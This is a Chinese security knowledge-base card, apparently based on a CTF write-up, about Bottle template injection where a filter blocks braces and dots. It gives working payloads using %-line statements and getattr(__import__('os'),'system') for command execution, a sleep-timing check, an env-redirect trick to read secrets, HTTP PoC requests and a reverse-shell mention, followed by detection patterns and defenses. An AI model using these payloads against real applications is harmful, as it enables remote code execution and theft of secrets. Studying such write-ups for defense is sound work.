---
id: web-python-ssti-bottle-brace-dot-banned-getattr-noecho-exfil
title: Bottle SSTI 同时禁花括号与点号：% 行语句加 getattr 绕过，无回显用 sleep 计时与重定向文件外带
type: scenario
domain: web
path: web/python/ssti
technique: bottle-ssti-brace-dot-getattr-noecho
tags:
- web
- python
- bottle
- simpletemplate
- ssti
- waf-bypass
- getattr
- no-echo
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1037
  verified_at: '2026-12-10T10:32:07+08:00'
  notes: 已对照原文全文与全部 9 张图核对：ezdash 过滤禁 { } . 三字符、% 行语句 + getattr(__import__(os),system) 绕双过滤、sleep 5 计时确认、env > 2 重定向后 path=2 按模板文件名加载外带 flag 均与原文一致；图02 官方文档支撑 % 行语法、图04-08 支撑 route/add_route 原理；无来源泄漏；原文未标注 Bottle 版本，未设 affected_versions
url: /docs/web/python/ssti/web-python-ssti-bottle-brace-dot-banned-getattr-noecho-exfil/
draft: false
kb_aliases:
- ezdash
- bottle 点号被禁
- getattr 绕过点号过滤
- '% 行语句绕过花括号'
- 无回显 sleep 计时
- env 重定向读文件外带
---

## 一句话结论

Bottle 应用把 `request.query.get('path')` 直接交给 `bottle.template(path)` 当模板源码渲染，过滤器只禁 `{`、`}`、`.` 三个字符：用行首 `%` 的 Python 语句即可绕开花括号限制（`bottle.template` 见 `%` 即按源码解析），用 `getattr(__import__('os'),'system')` 的字符串取属性绕过点号；命令无回显时先用 `sleep 5` 计时确认执行，再把 `env > 2` 重定向到当前目录文件，最后以 `path=2` 让模板引擎把该文件当模板加载读出 flag。

## 原理

- **入口**：`/render` 中 `path = bottle.request.query.get('path')`，过滤 `path.find("{")>=0 or path.find("}")>=0 or path.find(".")>=0` 即返回 Hacker，然后 `return bottle.template(path)`。`bottle.template()` 对首参字符串：含 `\n`/`{`/`%`/`$` 任一字符就按模板源码解析（`SimpleTemplate(source=path)`），因此 `path` 直接成为模板源码。
- **绕花括号**：SimpleTemplate 支持行首 `%` 的 Python 语句（`<% %>` 块同理），不依赖 `{}`；`path` 以 `%` 开头时整串即一条语句行，`%` 与括号、引号、下划线均不在过滤集内。
- **绕点号**：表达式 `__import__('os').system('calc')` 含 `.` 会被拦；改用 `getattr(obj, 'name')` 形式：`getattr(__import__('os'), 'system')('calc')`——取属性通过字符串参数完成，载荷中不出现点号，从而同时满足禁 `{}` 与禁 `.`。
- **无回显的确认与外带**：`os.system` 的输出直接进服务进程 stdout，不回传 HTTP；先用 `getattr(__import__('os'), 'system')('sleep 5')` 对比响应耗时确认代码执行；需要数据时利用 shell 重定向把 `env` 写入 Web 进程当前目录的文件 `2`（`env > 2`），再请求 `path=2`——该值不含 `{}`/`.`/换行/`%`，`bottle.template` 按模板**文件名**加载（TEMPLATE_PATH 默认含 `./`），文件内容（环境变量中的 flag）被当模板渲染返回。
- **为什么成立**：过滤器按原始字符串做字符级黑名单，而模板引擎有两种独立代码通道（表达式/语句行）与字符串取属性语法；只要过滤器未覆盖全部语法入口，等价语义即可用其它字形表达。

## 触发条件

- Bottle 应用把用户输入直接作为 `template()` 的首参（模板源码或模板文件名），而不是作为模板变量；
- 过滤器只拦 `{`、`}`、`.` 等少量字符，未拦行首 `%`、`<%`、下划线、括号与关键字 `__import__`/`getattr`；
- 目标进程允许执行系统命令；无回显场景下需要可写的当前目录（TEMPLATE_PATH 含 `./`）用于重定向外带；
- 响应耗时可用于布尔/计时判断。

## 利用步骤

1. 探测确认：`/render?path=%25%20getattr%28__import__%28%27os%27%29%2C%27system%27%29%28%27sleep%205%27%29`（即 `% getattr(__import__('os'),'system')('sleep 5')`），响应变慢 5 秒即证明执行。
2. 本地/回显环境直接：`% getattr(__import__('os'), 'system')('calc')`。
3. 无回显外带：`% getattr(__import__('os'), 'system')('env > 2')`，把环境变量（含 flag）写入当前目录文件 `2`。
4. 读取：GET `/render?path=2`，模板引擎按文件名加载 `2` 并渲染，响应中即含 flag。
5. 也可把命令换成反弹 shell/写文件，按授权范围验证。

## PoC

```http
GET /render?path=%25%20getattr(__import__(%27os%27)%2C%27system%27)(%27env%20%3E%202%27) HTTP/1.1
Host: target
```

```http
GET /render?path=2 HTTP/1.1
Host: target
```

原文验证：`% getattr(__import__('os'), 'system')('calc')` 本地弹计算器；`('sleep 5')` 使响应延迟 5 秒；`('env > 2')` 后访问 `?path=2` 成功拿到 flag。

## 变体与关联

- 变体：点号禁用时还可用中括号链（`__import__('os')['system']`）或 `attr` 过滤器（Jinja2）；Bottle 下 `getattr` 最直接。花括号禁用时 `<% %>` 块语句同样可用。
- 变体：无回显外带除重定向到模板目录外，还可用 `os.popen(cmd).read()` 返回值不输出、写静态目录、DNS/HTTP 外带或时间盲注。
- 关联：库内 `web-python-ssti-bottle-unicode-octal-walrus-bypass`（Unicode/八进制/海象绕过）、`web-python-ssti-bottle-percent-builtins-cross-request-staging`（% 行语句跨请求拼 builtins）、`web-python-ssti-noecho-dot-banned-request-params-exec-reverse-shell`（Pyramid/Jinja2 禁点号用中括号，属不同框架与构造）与本卡互补；通用入口原理见 `web-python-ssti-bottle-brace-strip-percent-line-memshell`。

## 检测与防御

- 检测：`path`/模板名参数出现行首 `%`、`%0a%`、`getattr(`、`__import__`、`system`、`sleep`、重定向符 `>`；模板文件参数指向工作目录中刚生成的文件（如 `path=2`）；同一会话出现计时探测后紧接可疑文件读取。
- 防御：不要把用户输入作为 `template()` 首参；模板名使用固定枚举或严格白名单（拒绝 `%`、`$`、`{`、`}`、`.`、换行）；模板渲染使用独立受限环境并禁用代码语句；工作目录与模板目录分离且不可写；WAF 按解码后内容匹配危险语法而非仅字符黑名单。
